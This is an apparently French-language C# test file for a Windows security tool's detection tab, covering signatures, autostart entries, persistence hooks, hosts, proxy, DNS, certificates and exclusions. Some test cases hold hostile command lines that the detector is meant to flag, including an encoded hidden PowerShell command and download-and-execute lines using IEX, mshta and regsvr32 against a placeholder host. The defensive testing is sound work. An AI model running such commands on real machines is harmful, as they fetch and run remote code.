using Hygie.Coeur.Optimisation;
using Hygie.Coeur.Programmes;
using Hygie.Coeur.Securite;
using Hygie.Coeur.Supervision;
using Hygie.Coeur.Systeme;
using Microsoft.Win32;

namespace Hygie.Tests;

/// <summary>L'onglet « À reconnaître » : signatures, programmes lancés tout seuls, accroches, réseau, certificats, exclusions.</summary>
public sealed class ReconnaitreTests : IDisposable
{
    // Ni le dossier temporaire ni Téléchargements : ce qui s'y lance est justement une alerte.
    private readonly string _bac = Directory.CreateDirectory(Path.Combine(AppContext.BaseDirectory, "reconnaitre-" + Guid.NewGuid().ToString("N"))).FullName;
    private readonly string _cheminCle = @"Software\Hygie.Tests\" + Guid.NewGuid().ToString("N");
    private readonly RegistryKey _cle;

    public ReconnaitreTests() => _cle = Registry.CurrentUser.CreateSubKey(_cheminCle);

    public void Dispose()
    {
        _cle.Dispose();
        Registry.CurrentUser.DeleteSubKeyTree(_cheminCle, throwOnMissingSubKey: false);
        Directory.Delete(_bac, recursive: true);
    }

    private string Fichier(string nom, string contenu = "")
    {
        var chemin = Path.Combine(_bac, nom);
        File.WriteAllText(chemin, contenu);
        return chemin;
    }

    private static readonly string Cmd = Path.Combine(Environment.SystemDirectory, "cmd.exe");

    // --- Signatures ---

    [Fact]
    public void Un_programme_de_Windows_est_signe_par_un_catalogue() => Assert.True(Signatures.Lire(Cmd).EstMicrosoft);

    [Fact]
    public void Un_fichier_change_apres_sa_signature_se_voit()
    {
        // Le moteur .NET porte sa signature dans le fichier, au contraire de cmd.exe.
        var source = Path.Combine(Path.GetDirectoryName(typeof(object).Assembly.Location)!, "coreclr.dll");
        Assert.True(Signatures.Lire(source).Etat == EtatSignature.Valide);
        var octets = File.ReadAllBytes(source);
        octets[4000] ^= 1;
        var abime = Path.Combine(_bac, "abime.dll");
        File.WriteAllBytes(abime, octets);
        Assert.Equal(EtatSignature.Rompue, Signatures.Lire(abime).Etat);
    }

    [Fact]
    public void Sans_signature_et_sans_fichier_ne_se_confondent_pas()
    {
        Assert.Equal(EtatSignature.Absente, Signatures.Lire(typeof(ReconnaitreTests).Assembly.Location).Etat);
        Assert.Equal(EtatSignature.Inconnue, Signatures.Lire(Path.Combine(_bac, "absent.exe")).Etat);
        Assert.Equal("", Signatures.Lire(Path.Combine(_bac, "absent.exe")).Phrase);
    }

    // --- Programmes lancés tout seuls ---

    private static IReadOnlyList<Inconnu> Programmes(EtatSignature etat, params LanceSeul[] lances) => ARecognaitre.Programmes(lances, _ => new Signature(etat, "Exemple SA")).ToList();

    [Fact]
    public void Un_programme_signe_ne_se_montre_pas_les_autres_une_seule_fois()
    {
        var outil = Fichier("outil.exe");
        LanceSeul[] lances = [new("le service A", outil, outil, true), new("la tâche B", outil.ToUpperInvariant(), outil, false)];
        Assert.Empty(Programmes(EtatSignature.Valide, lances));
        Assert.Empty(Programmes(EtatSignature.Inconnue, lances));
        var vu = Assert.Single(Programmes(EtatSignature.Absente, lances));
        Assert.Equal(Niveau.Information, vu.Niveau);
        Assert.StartsWith("Se lance avec tous les droits. Par le service A, la tâche B.", vu.Detail, StringComparison.Ordinal);
        Assert.Equal(Niveau.Alerte, Assert.Single(Programmes(EtatSignature.Rompue, lances)).Niveau);
    }

    [Fact]
    public void Un_programme_sans_signature_dans_le_dossier_temporaire_alerte()
    {
        var passager = Path.Combine(Path.GetTempPath(), "hygie-passager.exe");
        Assert.Equal(Niveau.Alerte, Assert.Single(Programmes(EtatSignature.Absente, new LanceSeul("le démarrage (x)", passager, passager, false))).Niveau);
    }

    [Fact]
    public void Le_script_compte_plus_que_le_programme_qui_le_lance()
    {
        var script = Fichier("veille.py");
        var journal = Fichier("veille.log");
        var vu = Assert.Single(Programmes(EtatSignature.Absente, new LanceSeul("la tâche Veille", Cmd, $"\"{Cmd}\" /c \"\"C:\\Outils\\python.exe\" \"{script}\" >> \"{journal}\"\"", false)));
        Assert.Equal("Script lancé tout seul : veille.py", vu.Titre);
        Assert.Equal(script, vu.Chemin);
        // Sans fichier nommé, il n'y a rien à reconnaître.
        Assert.Empty(Programmes(EtatSignature.Absente, new LanceSeul("la tâche", Cmd, $"\"{Cmd}\" /c exit", false)));
    }

    [Fact]
    public void La_bibliotheque_de_rundll32_est_jugee_sur_sa_signature()
    {
        var dll = Fichier("outil.dll");
        var lance = new LanceSeul("le démarrage (x)", Path.Combine(Environment.SystemDirectory, "rundll32.exe"), $"rundll32.exe \"{dll}\",Demarrer", false);
        Assert.Equal("Sans signature : outil.dll", Assert.Single(Programmes(EtatSignature.Absente, lance)).Titre);
        Assert.Empty(Programmes(EtatSignature.Valide, lance));
    }

    [Theory]
    [InlineData("powershell.exe -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA", true)]
    [InlineData("powershell.exe -NoProfile -c \"IEX (New-Object Net.WebClient).DownloadString('http://x.exemple/a')\"", true)]
    [InlineData("mshta.exe https://x.exemple/a.hta", true)]
    [InlineData("regsvr32.exe /s /n /u /i:http://x.exemple/a.sct scrobj.dll", true)]
    [InlineData("powershell.exe -ExecutionPolicy Bypass -File C:\\n-existe-pas\\a.ps1", false)]
    [InlineData("cmd.exe /c echo rien", false)]
    public void Une_commande_qui_se_cache_alerte(string commande, bool alerte)
    {
        var vus = Programmes(EtatSignature.Valide, new LanceSeul("la tâche x", Path.Combine(Environment.SystemDirectory, commande.Split(' ')[0]), commande, false));
        Assert.Equal(alerte, vus.Any(v => v.Niveau == Niveau.Alerte));
    }

    [Fact]
    public void Un_service_heberge_se_juge_sur_sa_bibliotheque()
    {
        using (var k = _cle.CreateSubKey(@"SYSTEM\CurrentControlSet\Services\heberge"))
        {
            k.SetValue("ImagePath", @"%SystemRoot%\System32\svchost.exe -k netsvcs", RegistryValueKind.ExpandString);
            k.SetValue("Type", 0x20, RegistryValueKind.DWord);
            k.SetValue("Start", 2, RegistryValueKind.DWord);
            using var p = k.CreateSubKey("Parameters");
            p.SetValue("ServiceDll", @"%SystemRoot%\System32\heberge.dll", RegistryValueKind.ExpandString);
        }
        Assert.Contains(ARecognaitre.DesServices(_cle), l => l.Programme!.EndsWith(@"\System32\heberge.dll", StringComparison.OrdinalIgnoreCase) && l.TousDroits);
    }

    // --- Accroches ---

    [Fact]
    public void Les_accroches_d_origine_se_taisent_les_autres_alertent()
    {
        var origine = new Dictionary<string, string>
        {
            ["Coquille de Windows (Shell)"] = "explorer.exe", ["Coquille de ce compte"] = "", ["Ouverture de session (Userinit)"] = Path.Combine(Environment.SystemDirectory, "userinit.exe") + ",",
            ["Bibliothèques chargées partout (AppInit_DLLs)"] = @"C:\x.dll", ["Modules d'authentification (LSA)"] = "\"\"", [@"PATH de la machine : C:\Outils"] = "présent",
        };
        Assert.Empty(ARecognaitre.Accroches(origine, appInitActif: false));
        Assert.Equal(Niveau.Alerte, Assert.Single(ARecognaitre.Accroches(origine, appInitActif: true)).Niveau);
        origine["Coquille de Windows (Shell)"] = @"explorer.exe, C:\x.exe";
        origine["Ouverture de session (Userinit)"] += @"C:\x.exe";
        origine["Modules d'authentification (LSA)"] = "kerberos, msv1_0, voleur";
        origine["Lancement détourné de taskmgr.exe"] = @"C:\Outils\gestionnaire.exe";
        var vus = ARecognaitre.Accroches(origine, appInitActif: false).ToList();
        Assert.Equal(4, vus.Count);
        Assert.Equal("Lancement détourné de taskmgr.exe", Assert.Single(vus, v => v.Niveau == Niveau.Information).Titre);
    }

    [Fact]
    public void Ce_Windows_ci_ne_montre_pas_ses_propres_reglages() =>
        Assert.Empty(ARecognaitre.Accroches(Releves.Accroches().Where(a => a.Key.StartsWith("Ouverture", StringComparison.Ordinal)).ToDictionary(), appInitActif: false));

    [Fact]
    public void Seul_un_abonnement_WMI_qui_lance_quelque_chose_compte() =>
        Assert.Equal("Commande lancée sur un événement (WMI) : x", Assert.Single(ARecognaitre.Abonnements([("NTEventLogEventConsumer", "SCM Event Log Consumer", ""), ("CommandLineEventConsumer", "x", "cmd /c y")])).Titre);

    // --- Réseau ---

    [Fact]
    public void Le_fichier_hosts_distingue_bloquer_et_detourner()
    {
        string[] lignes = ["# commentaire", "127.0.0.1 localhost", "0.0.0.0 pub.exemple # publicité", "192.168.1.2 host.docker.internal", "", "pas-une-adresse nom"];
        Assert.Empty(ARecognaitre.Hosts(lignes));
        var vus = ARecognaitre.Hosts([.. lignes, "203.0.113.9 banque.exemple www.banque.exemple", "0.0.0.0\twww.kaspersky.com"]).ToList();
        Assert.Equal("2 adresses détournées par le fichier hosts", vus[0].Titre);
        Assert.Contains("banque.exemple vers 203.0.113.9", vus[0].Detail, StringComparison.Ordinal);
        Assert.Equal(Niveau.Alerte, vus[1].Niveau);
    }

    [Fact]
    public void Un_relais_allume_se_montre_un_relais_eteint_non()
    {
        using (var k = _cle.CreateSubKey(@"Software\Microsoft\Windows\CurrentVersion\Internet Settings"))
        {
            k.SetValue("ProxyServer", "203.0.113.9:8080");
            k.SetValue("ProxyEnable", 0);
            Assert.Empty(ARecognaitre.Proxys(_cle));
            k.SetValue("ProxyEnable", 1);
        }
        Assert.Single(ARecognaitre.Proxys(_cle));
    }

    [Theory]
    [InlineData("1.1.1.1,8.8.8.8", false)]
    [InlineData("192.168.1.1", false)]
    [InlineData("", false)]
    [InlineData("45.11.22.33", true)]
    public void Seul_un_serveur_DNS_peu_connu_se_montre(string serveurs, bool montre)
    {
        using (var k = _cle.CreateSubKey(@"SYSTEM\CurrentControlSet\Services\Tcpip\Parameters\Interfaces\{essai}"))
            k.SetValue("NameServer", serveurs);
        Assert.Equal(montre, ARecognaitre.ServeursDns(_cle).Any());
    }

    // --- Certificats, exclusions ---

    [Fact]
    public void Seule_une_autorite_inconnue_de_Microsoft_se_montre()
    {
        var (connue, ajoutee) = (new string('A', 40), new string('B', 40));
        var vu = Assert.Single(ARecognaitre.Racines(new Dictionary<string, string> { [connue] = "Microsoft", [ajoutee] = "Filtre Exemple" }, e => e == connue));
        Assert.Equal(("Autorité de confiance ajoutée : Filtre Exemple", Niveau.Information), (vu.Titre, vu.Niveau));
    }

    [Theory]
    [InlineData(@"C:\", true)]
    [InlineData(".exe", true)]
    [InlineData("ps1", true)]
    [InlineData(@"%USERPROFILE%\*", true)]
    [InlineData(@"C:\Projets\jeu", false)]
    [InlineData("obj", false)]
    public void Une_exclusion_trop_large_alerte(string exclusion, bool large) =>
        Assert.Equal(large ? Niveau.Alerte : Niveau.Information, Assert.Single(ARecognaitre.Exclusions([exclusion])).Niveau);

    [Fact]
    public void Je_connais_vaut_pour_cette_chose_la_seulement()
    {
        Inconnu un = new("script a", "Un", "", "", Niveau.Alerte), autre = new("script b", "Autre", "", "", Niveau.Alerte), calme = new("script c", "Calme", "", "");
        var p = new Preferences { SecuriteEcartee = { ["inconnu : script a"] = DateTime.Now } };
        Assert.Equal("Autre.", VerificationGenerale.Lancements([un, autre, calme], p).Detail);
        Assert.Equal(Niveau.Bon, VerificationGenerale.Lancements([un, calme], p).Niveau);
    }

    [Fact]
    public void Ce_qui_n_a_pas_ete_lu_ne_passe_pas_pour_normal()
    {
        var point = VerificationGenerale.Lancements([], new Preferences(), ["les services"]);
        Assert.Equal(Niveau.Information, point.Niveau);
        Assert.Contains("les services", point.Detail);
        // Une alerte trouvée ailleurs passe devant.
        Assert.Equal(Niveau.Alerte, VerificationGenerale.Lancements([new("a", "Un", "", "", Niveau.Alerte)], new Preferences(), ["les services"]).Niveau);
        var quatre = Enumerable.Range(1, 4).Select(i => new Inconnu($"{i}", $"N{i}", "", "", Niveau.Alerte));
        Assert.Equal("N1 ; N2 ; N3…", VerificationGenerale.Lancements(quatre, new Preferences()).Detail);
    }

    // --- Ce que les mises à jour corrigent, les nouvelles protections ---

    [Fact]
    public void Une_mise_a_jour_compte_les_failles_qu_elle_ferme()
    {
        Faille Une(string correction) => new("CVE-2026-1", 8, DateTime.Today, false, false, correction);
        LogicielTouche touche = new("Lecteur", "3.1", false, [Une("3.2"), Une("plus récente que 3.4"), Une("")], "");
        Assert.Equal([0, 1, 1, 2], new[] { "3.1.9", "3.2", "3.4", "3.4.1" }.Select(touche.Corrigees));
        Assert.Equal(0, touche.Corrigees("Unknown"));
    }

    [Fact]
    public void Un_nom_coupe_par_winget_se_reconnait()
    {
        MiseAJour entier = new("Lecteur", "Exemple.Lecteur", "1", "2", "winget"), coupe = entier with { Nom = "Lecteur de très lon…" };
        Assert.True(entier.Designe("lecteur"));
        Assert.False(entier.Designe("Lecteur Pro"));
        Assert.True(coupe.Designe("Lecteur de très longs films"));
    }

    [Fact]
    public void Les_certificats_de_demarrage_se_disent_tant_qu_ils_ne_sont_pas_renouveles()
    {
        Assert.Equal(Niveau.Bon, ProtectionsWindows.DemarrageSecurise("Updated").Niveau);
        Assert.Equal(Niveau.Bon, ProtectionsWindows.DemarrageSecurise(null).Niveau);
        Assert.Equal(Niveau.Information, ProtectionsWindows.DemarrageSecurise("NotStarted").Niveau);
        Assert.Equal(Niveau.Alerte, ProtectionsWindows.Inviolable(false).Niveau);
    }

    [Fact]
    public void Un_nouveau_venu_au_demarrage_dit_qui_l_a_signe()
    {
        Assert.StartsWith("Signé par Microsoft", CatalogueSupervision.Signe($"\"{Path.Combine(Environment.SystemDirectory, "svchost.exe")}\" x"), StringComparison.Ordinal);
        // La signature de l'interpréteur ne dit rien du script.
        Assert.Equal($"\"{Cmd}\" /c x", CatalogueSupervision.Signe($"\"{Cmd}\" /c x"));
        Assert.Equal(@"C:\n-existe-pas\a.exe", CatalogueSupervision.Signe(@"C:\n-existe-pas\a.exe"));
    }

    // --- Carte mère ---

    [Fact]
    public void Le_programme_de_la_carte_mere_se_dit_meme_signe_jusqu_a_ce_qu_on_l_empeche()
    {
        var programme = Fichier("wpbbin.exe");
        IReadOnlyList<Inconnu> Vus(EtatSignature etat, string fichier) => ARecognaitre.CarteMere(fichier, _cle, _ => new Signature(etat, "Exemple SA")).ToList();
        Assert.Empty(Vus(EtatSignature.Valide, Path.Combine(_bac, "absent.exe")));
        Assert.Equal(Niveau.Information, Assert.Single(Vus(EtatSignature.Valide, programme)).Niveau);
        Assert.Equal(Niveau.Alerte, Assert.Single(Vus(EtatSignature.Absente, programme)).Niveau);
        using var k = _cle.CreateSubKey(@"SYSTEM\CurrentControlSet\Control\Session Manager");
        k.SetValue("DisableWpbtExecution", 1, RegistryValueKind.DWord);
        Assert.Empty(Vus(EtatSignature.Valide, programme));
    }

    [Fact]
    public void Une_commande_arretee_par_l_antivirus_ne_passe_pas_pour_un_fichier()
    {
        var vu = CatalogueSupervision.ObjetVise(@"CmdLine:_C:\Program Files\Outils\bash.exe -c " + new string('x', 900));
        Assert.StartsWith("Une commande de bash.exe, pas un fichier.", vu, StringComparison.Ordinal);
        Assert.True(vu.Length < 400);
        Assert.Equal(@"C:\Temp\a.exe", CatalogueSupervision.ObjetVise(@"file:_C:\Temp\a.exe"));
        Assert.Equal("autre", CatalogueSupervision.ObjetVise("autre"));
    }
}
